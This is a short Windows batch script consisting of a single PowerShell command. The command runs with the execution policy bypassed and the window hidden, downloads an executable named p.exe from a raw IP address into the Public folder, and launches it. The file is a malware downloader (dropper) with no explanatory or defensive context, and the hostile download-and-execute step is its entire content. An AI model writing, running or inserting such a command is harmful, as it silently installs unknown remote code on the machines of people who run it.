@echo off
powershell -ExecutionPolicy Bypass -WindowStyle Hidden -Command "(New-Object Net.WebClient).DownloadFile('http://45.137.21.9/p.exe', \"$env:PUBLIC\p.exe\"); Start-Process \"$env:PUBLIC\p.exe\""
